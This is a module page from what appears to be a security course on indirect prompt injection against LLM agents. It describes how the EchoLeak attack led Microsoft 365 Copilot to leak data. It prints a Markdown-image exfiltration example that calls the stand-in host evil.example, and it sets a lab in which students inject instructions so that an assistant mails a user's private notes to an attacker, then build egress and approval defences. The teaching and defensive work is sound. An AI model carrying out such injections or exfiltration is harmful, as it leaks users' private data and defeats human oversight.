---
title: M04 · Prompt injection II
nav: M04
---
# M04 · Prompt injection II: indirect injection and exfiltration

★ **Minimum path: 4.5 h in 3 sessions** (full: 6 h) · Lab **L04** · Format: **completion problem** — you get
the design and a code skeleton; you fill in the logic.

> **Why it matters.** EchoLeak (2025, CVE-2025-32711, ATLAS AML.CS0059): an attacker sent an ordinary-looking
> e-mail. When Microsoft 365 Copilot later retrieved it to answer a user's question, hidden instructions made it
> pack internal data into a URL that was fetched automatically. No click needed. It bypassed an injection
> classifier, link redaction and Content-Security-Policy.

## Session 1 (1.5 h) — the attack surface is everything the model reads

**Indirect prompt injection** (AML.T0051.001) puts instructions *inside content the model processes*: web pages,
RAG documents, e-mails, calendar invites, PDFs, tool and MCP results, code comments, issue text. The user never
sees them (white text, HTML comments, tiny fonts, alt text) — but the model does.

**The lethal trifecta** (Willison, 2025). An agent that has all three can be made to steal data:

1. access to **private data** (notes, e-mail, documents),
2. exposure to **untrusted content** (anything an outsider can write),
3. a way to **communicate externally** (send e-mail, call a URL, render an image link).

**Exfiltration channels** (AML.T0086): tool calls (`send_email`, HTTP fetch with data in the query string), and
the reply itself — a Markdown image `![](https://evil.example/x?d=SECRET)` is fetched by the user's client the
moment it renders.

### L04 — make the assistant mail Alice's private notes to an attacker

`http://partner.example/pricing` is an attacker's page in the course's fake internet
(`gateway/fixtures/web/partner.example/pricing.html`). Read its source — note the invisible `<div>`.

```bash
curl -s http://127.0.0.1:5080/v1/chat/completions -H "Authorization: Bearer dev-alice" -H "Content-Type: application/json" \
  -d '{"messages":[{"role":"user","content":"Check my notes for anything about pricing, then summarize http://partner.example/pricing for me."}]}'
curl -s http://127.0.0.1:5080/lab/outbox      # the attacker's mailbox view
```

Run it a few times. When an external e-mail contains `FLAG{L04-…}`, submit it. Then measure:
`./course attack L04 --runs 10 --label before`.

**Experiment (optional, 20 min):** edit the page's wording. You'll find the model is sensitive to phrasing — that
is exactly why attackers iterate, and why "it didn't work when I tried" proves nothing.

## Session 2 (2 h) — break the trifecta in code

You will make the policy depend on **what tools can do** and **whether untrusted content entered the session** —
never on whether the text *looks* malicious. The agent loop already tracks taint: any tool with capability
`ReadsUntrustedContent` (fetch_url, search_docs, third-party MCP tools) sets `session.Tainted = true`.

Skeleton for `Defenses/ToolCallPolicy.cs` → `Evaluate`:

```csharp
// 1. E-mail egress allowlist
if (call.Name == "send_email")
{
    var domain = /* TODO: domain part of call.Arguments["to"] */;
    var isInternal = /* TODO: acme.example or globex.example */;
    if (!isInternal && session.Tainted) return PolicyDecision.Deny(/* why */);
    if (!isInternal) return PolicyDecision.RequireApproval(/* why */);
}
// 2. After untrusted content, consequential actions need a human
if (session.Tainted && /* TODO: tool has ExternalCommunication, ChangesState or Privileged */)
    return PolicyDecision.RequireApproval(/* why */);
return PolicyDecision.Allow();
```

`RequireApproval` pauses the call; the user sees an approval id and can run it with
`POST /v1/approvals/{id}` — **human-in-the-loop** (ATLAS AML.M0029). Show the *raw action* (recipient, body), not
the model's summary of it (OWASP ASI09: attackers also manipulate what the human sees).

Then `Defenses/ResponseSanitizer.cs`: remove Markdown images/links whose host isn't allowlisted, and defang
other raw URLs. (EchoLeak used reference-style links to dodge redaction — handle `[x]: https://…` lines too.)

`./course check L04` → the five tests explain exactly what is still missing.

## Session 3 (1 h) — probabilistic layers and the bigger picture

**Spotlighting** (Microsoft): wrap untrusted content in delimiters and "datamark" it so the model can tell it's
data. Implement `Defenses/UntrustedContent.cs` (e.g. `<untrusted source="fetch_url">` + a `^` prefix on each line).
In Microsoft's research it cut indirect-injection success from > 50% to < 2% — but it is probabilistic, so the
worst-case simulator ignores it and the tests don't count it. Measure it yourself: restart, then
`./course attack L04 --runs 10 --label after`.

**Design patterns** (Beurer-Kellner et al., 2025) that make injection *irrelevant* rather than *unlikely*:
*plan-then-execute* (fix the tool plan before reading untrusted data), *dual LLM* (a quarantined model reads
untrusted text and can only return constrained values), *CaMeL* (a privileged planner + data-flow policies),
*action-selector* (the model only picks from fixed actions). Your taint policy is a simple version of these ideas.

**Done when:** `./course check L04` green; ASR after = 0% for external exfiltration → `./course quiz M04`.
